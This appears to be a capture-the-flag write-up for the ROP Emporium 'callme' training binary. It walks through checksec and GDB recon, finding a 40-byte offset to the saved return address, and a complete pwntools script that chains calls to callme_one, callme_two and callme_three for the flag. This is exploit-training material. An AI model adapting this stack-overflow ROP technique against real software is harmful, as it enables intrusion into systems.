# Callme

{% embed url="https://ropemporium.com/challenge/callme.html" %}

<figure><img src="../../../.gitbook/assets/image (15).png" alt=""><figcaption></figcaption></figure>

## Recon

First, Check program security

<figure><img src="../../../.gitbook/assets/image (12).png" alt=""><figcaption></figcaption></figure>

Alright, no canary and no PIE. Next lets inspect using GDB

<figure><img src="../../../.gitbook/assets/image (13).png" alt=""><figcaption></figcaption></figure>

There is 5 defined functions. But there is also some linked function.

<figure><img src="../../../.gitbook/assets/image (16).png" alt=""><figcaption></figcaption></figure>

All those `plt` called later in `usefulFunction`. `main` function as usual just caller for `pwnme` function.&#x20;

Let's see what callme\_one, callme\_two, and callme\_three do.

So seems like those 3 functions is the function that decrypt the flag later so we need to visit each of them.&#x20;

Each of them will check its 3 arguments if its matched with `0xdeadbeefdeadbeef` and `0xcafebabecafebabe` also `0xd00df00dd00df00d`.

## Exploit steps

{% stepper %}
{% step %}
### Find saved RIP offsets

<figure><img src="../../../.gitbook/assets/image (17).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (18).png" alt=""><figcaption></figcaption></figure>

We got the offset is 40.
{% endstep %}

{% step %}
### Scripting

Now, we can do scripting directly. We know the offsets and the gadget is already defined in `usefulGadget` so no need to find it again.&#x20;

```python
#!/usr/bin/env python3
from pwn import *

exe = context.binary = ELF('callme', checksec=False)

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.REMOTE:
        host = args.HOST or 'localhost'
        port = int(args.PORT or 1337)
        return remote(host, port)
    elif args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

gdbscript = '''
continue
'''.format(**locals())

io = start()

# Call me 1
payload = flat(
        b"A" * 40, 
        exe.sym["usefulGadgets"],
        0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d,
        exe.plt["callme_one"]
)

# Call me 2
payload += flat(
        exe.sym["usefulGadgets"],
        0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d,
        exe.plt["callme_two"]
)

# Call me 3 
payload += flat(
        exe.sym["usefulGadgets"],
        0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d,
        exe.plt["callme_three"]
)


io.sendline(payload)
io.interactive()
```
{% endstep %}
{% endstepper %}

## Flag

<figure><img src="../../../.gitbook/assets/image (19).png" alt=""><figcaption></figcaption></figure>
